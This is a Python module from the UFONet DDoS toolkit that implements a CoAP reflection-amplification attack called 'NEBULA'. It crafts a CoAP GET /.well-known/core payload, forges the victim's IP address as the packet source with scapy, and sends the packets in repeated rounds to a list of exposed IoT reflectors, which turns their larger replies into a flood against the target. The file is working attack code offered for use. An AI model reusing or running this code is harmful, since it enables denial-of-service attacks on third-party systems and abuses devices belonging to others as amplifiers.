#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
This file is part of the UFONet project, https://ufonet.03c8.net

Copyright (c) 2013/2026 | psy <epsylon@riseup.net>

You should have received a copy of the GNU General Public License along
with UFONet; if not, write to the Free Software Foundation, Inc., 51
Franklin St, Fifth Floor, Boston, MA  02110-1301  USA
"""
from core.mods._attack_common import AttackConfig, AttackError, resolve_target_ip
from core._target import target_host_port
import sys, random, socket
from urllib.parse import urlparse
try:
    from scapy.all import *
except ImportError:
    from core._ensure import ensure
    if ensure('scapy.all', 'scapy') is None:
        print("\nError importing: scapy lib.\n")
        sys.exit(2)
    from scapy.all import *

coap_file = "botnet/coap.txt"

# UFONet CoAP Amplification (NEBULA) - amp factor ~30x (RFC 7252, GET /.well-known/core)
def nebulize(ip, rounds, cfg=None):
    cfg = cfg if cfg is not None else AttackConfig()
    n=0
    try:
        from core._botnet import load_botnet_file, warn_placeholders
        reflectors, _empty, _all_placeholder = load_botnet_file(coap_file)
        if _empty:
            print("[Error] [AI] [NEBULA] botnet/coap.txt is empty -> [Aborting!]")
            return
        if _all_placeholder:
            warn_placeholders("NEBULA", coap_file, kind="coap")
            return
        payload = (b'\x40\x01\x12\x34'
                   b'\xbb' + b'.well-known'
                   + b'\x04' + b'core')
        for x in range(int(rounds)):
            cfg.pace()
            n += 1
            print("[Info] [AI] [NEBULA] Stretching 'nebula' ["+str(n)+"] toward iot mesh! -> [SLOWING!]")
            for r in reflectors:
                try:
                    sport = random.randint(2000, 65535)
                    packet = IP(dst=r, src=ip) / UDP(sport=sport, dport=5683) / Raw(load=payload)
                    send(packet, verbose=0)
                    print("[Info] [AI] [NEBULA] Stretched 'nebula' ["+str(n)+"] IS INTERACTING WITH ["+r+"] -> [AMPLIFYING!]")
                except Exception:
                    print("[Info] [AI] [NEBULA] Stretched 'nebula' ["+str(n)+"] FAILED to reach ["+r+"] -> [PASSING!]")
    except Exception:
        print("[Error] [AI] [NEBULA] Failing to engage... -> Is still target online? -> [Checking!]")

class COAP(object):
    def attacking(self, target, rounds, config=None):
        cfg = config if config is not None else AttackConfig()
        print("[Info] [AI] CoAP Amplification (NEBULA) is ready to fire: [", rounds, "nebulae ]")
        target = target_host_port(target)[0]
        try:
            ip = resolve_target_ip(target, allow_private=cfg.allow_private)
        except AttackError as _gate:
            print("[Error] [AI] [NEBULA] " + str(_gate))
            return
        nebulize(ip, rounds, cfg)
